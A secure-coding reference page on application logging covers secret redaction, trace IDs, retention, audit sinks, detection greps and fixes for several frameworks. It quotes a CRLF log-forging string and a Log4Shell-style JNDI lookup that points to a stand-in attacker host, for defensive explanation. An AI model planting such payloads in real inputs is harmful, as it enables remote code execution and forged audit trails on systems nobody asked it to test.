# Logging

## What it is

Logs are the audit trail and the forensics surface; they are also a **shipped secret-disclosure vector** if you log the wrong thing. The default posture: log **enough** to reconstruct who did what when (security events, auth outcomes, role changes, data exports, admin actions), and **never** log secret material (passwords, tokens, session IDs, full request bodies on auth endpoints, full PII unless legally compelled).

The other half of this topic is **log injection** — when attacker-controlled input lands in a log line and corrupts the format, hides traces, or (on log forwarders that parse markup) executes downstream actions.

## How it fails

- **Log a token**: `logger.info('auth', { token })` ends up in Datadog/CloudWatch indexed and searchable. Ban-list `no-secret-in-console-log`.
- **Log a request body** without scrubbing: `/login` POST body lands in the access log; the password column of the leaked log is enormous.
- **Log a stack trace into the user response**: `Flask debug=True` / `Django DEBUG=True` / `app.use(express-debug-error-handler)` in prod. Ban-list `no-flask-debug-true`, `no-django-debug-true-prod`.
- **Log injection (CRLF)**: attacker puts `\nINFO Logged in as admin` in a username field; subsequent grep can't tell real entries from forged ones.
- **Log4Shell-class (template-expansion)**: log frameworks that interpret `${jndi:ldap://evil/x}` in logged strings. Java's Log4j 2.x prior to 2.17.0 is the canonical case.
- **Per-request UUID missing**: a finding turns up in three services and you can't correlate. Always carry a trace ID.
- **No retention policy / unbounded retention**: logs from 2018 still searchable means a 2018 leak is still exploitable. Define retention; enforce.
- **No tamper-evidence on the audit log**: an attacker with prod access edits the log to hide their tracks. Send security events to an append-only sink (CloudTrail-style, or a separate WORM bucket).

## How to detect

- **Static (source review)**:
  - Run `node skill/scripts/ban-check.mjs <dir>` — flags `console.log(...password|token|secret...)`.
  - Grep auth handlers for body logging: `grep -RE "logger\\.(info|debug)\\(.*req\\.body"` and remove.
  - Search for debug-mode flags in prod paths: `grep -RE "DEBUG\\s*=\\s*True|debug\\s*=\\s*True|debug:\\s*true"` and confirm env-gated.
  - For Java: grep for `Log4j` < 2.17.0 in `pom.xml`/`build.gradle`.
- **Live (probe)**:
  - Only after `node skill/scripts/probe-auth.mjs <url>` returns `authorized: true`. Trigger an error to inspect:
    ```bash
    curl -sI "$URL/this-does-not-exist" | grep -E "X-Debug|Server|X-Powered-By"
    ```
  - Don't probe production logging surfaces; review log sinks with the engineer who owns them.

## How to fix

Canonical pattern:

1. **Allowlist what to log** (not denylist what to skip). Auth attempts log: `{ event, userId, ip, ua, outcome }` — never the password.
2. **Structured logs** (JSON) over free-form strings. Lets the sink scrub by field.
3. **Mask at the boundary**: a logger middleware redacts known sensitive keys (`password`, `token`, `authorization`, `cookie`, `secret`, `apiKey`).
4. **CRLF-strip** any user input that goes into a log line: `value.replace(/[\r\n]+/g, ' ')`.
5. **Trace IDs** (W3C `traceparent`) on every request; propagated to all downstream services.
6. **Retention policy** (e.g., 90 days for app logs, 1 year for security events, 7 years for financial). Enforce automatically.
7. **Security events to an append-only sink**: AWS CloudTrail / GCP Audit Logs / a separate WORM bucket / SIEM. Don't trust the same sink that the attacker can edit.

### Stack snippets

**Express (`pino` with redaction)**:
```js
import pino from 'pino';
const logger = pino({
  redact: {
    paths: [
      'req.headers.authorization', 'req.headers.cookie',
      'req.body.password', 'req.body.token', 'req.body.apiKey',
      'res.headers["set-cookie"]', '*.secret', '*.token',
    ],
    censor: '[REDACTED]',
  },
});
app.use((req, _res, next) => {
  req.log = logger.child({ traceId: req.headers['traceparent'] ?? randomUUID() });
  next();
});
app.post('/login', (req, res) => {
  req.log.info({ event: 'login.attempt', userId: req.body.email });   // never the password
  ...
});
```

**Next.js**: same `pino` pattern in route handlers. For client logs use `@sentry/nextjs` with `beforeSend` scrubbing sensitive paths.

**Django**:
```python
# settings.py
LOGGING = {
  'version': 1,
  'disable_existing_loggers': False,
  'formatters': {'json': {'()': 'pythonjsonlogger.jsonlogger.JsonFormatter'}},
  'filters': {'redact': {'()': 'myapp.logging.RedactSensitive'}},
  'handlers': {'console': {'class': 'logging.StreamHandler', 'formatter': 'json', 'filters': ['redact']}},
  'root': {'handlers': ['console'], 'level': 'INFO'},
}
# myapp/logging.py
class RedactSensitive(logging.Filter):
    SENSITIVE = re.compile(r'(password|token|secret|api[_-]?key)["\':=]\s*\S+', re.I)
    def filter(self, record):
        record.msg = self.SENSITIVE.sub(r'\1=<redacted>', str(record.msg))
        return True
```

**Flask**: `structlog` with a key-redaction processor. Wrap `request.form` in a masking helper before logging.

**FastAPI**: `structlog` + middleware that redacts known sensitive keys from request bodies before logging.

**Rails**:
```ruby
# config/application.rb
config.filter_parameters += [:password, :password_confirmation, :token, :secret, :api_key, :authorization]
# config/initializers/log_sanitize.rb
ActiveSupport::TaggedLogging.new(Rails.logger)
# In code:
Rails.logger.info({ event: 'login.attempt', user_id: user.id }.to_json)  # never params[:password]
```

**Spring (Logback)**:
```xml
<configuration>
  <appender name="STDOUT" class="ch.qos.logback.core.ConsoleAppender">
    <encoder class="net.logstash.logback.encoder.LogstashEncoder">
      <fieldNames><message>msg</message></fieldNames>
    </encoder>
  </appender>
  <root level="INFO"><appender-ref ref="STDOUT"/></root>
</configuration>
```
- Use `Log4j` ≥ 2.17.0 or `Logback` only; never log raw user input via `info("user said {}", input)` with a logger that performs string formatting expansion outside MDC.
- MDC for trace IDs: `MDC.put("traceId", traceId)`.

**Go (`zap`)**: `zap.NewProductionConfig()`; use `zap.String("event","login.attempt")`; never `zap.Reflect("body", req.Body)`.

**Static sites**: no server logs to speak of. Use the platform's edge logs (Cloudflare, Vercel Analytics) and disable any client-side console statements that include user data.

### Log injection (CRLF)

```js
const safe = (s) => String(s).replace(/[\r\n\t]+/g, ' ').slice(0, 1000);
log.info({ email: safe(req.body.email), event: 'login.attempt' });
```

### What to log (security events)

| Event | Log it? | Fields |
|---|---|---|
| Login attempt | yes | userId or email, ip, ua, outcome (success/fail/locked) |
| Password change | yes | userId, ip, ua |
| MFA enrolment / revoke | yes | userId, factor, ip |
| Permission/role change | yes | actor, subject, before, after |
| Data export | yes | actor, query, row count |
| Admin action | yes | actor, action, target |
| Password value | **never** | n/a |
| Session token | **never** | n/a |
| Full request body on `/login`, `/signup`, `/reset` | **never** | n/a |
| Stack trace to user-visible response | **never** in prod | err id only |

## Severity criteria

Cite the [severity ladder](../../SECURITY.md#severity-ladder) by tier name.

- Tokens / passwords / API keys logged to a searchable sink → **P0** (rotate as if leaked).
- Full PII (SSN, full DOB + name, full PAN) logged → **P0** to **P1** depending on volume and regulator scope (see `reference/privacy.md`).
- Stack traces with code paths in production responses → **P2** (info disclosure).
- Log injection (CRLF / Log4Shell-class library) → **P0** if remote-exploitable, **P2** if tamper-only.
- No audit trail at all on admin actions → **P2** ops gap.
- Retention exceeds policy → **P3** privacy gap.

## References

- OWASP: [Logging Vocabulary Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Logging_Vocabulary_Cheat_Sheet.html)
- OWASP: [Logging Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html)
- CWE-117: [Improper Output Neutralization for Logs](https://cwe.mitre.org/data/definitions/117.html)
- CWE-532: [Insertion of Sensitive Information into Log File](https://cwe.mitre.org/data/definitions/532.html)
- W3C Trace Context: <https://www.w3.org/TR/trace-context/>
- NIST SP 800-92 (Guide to Computer Security Log Management)
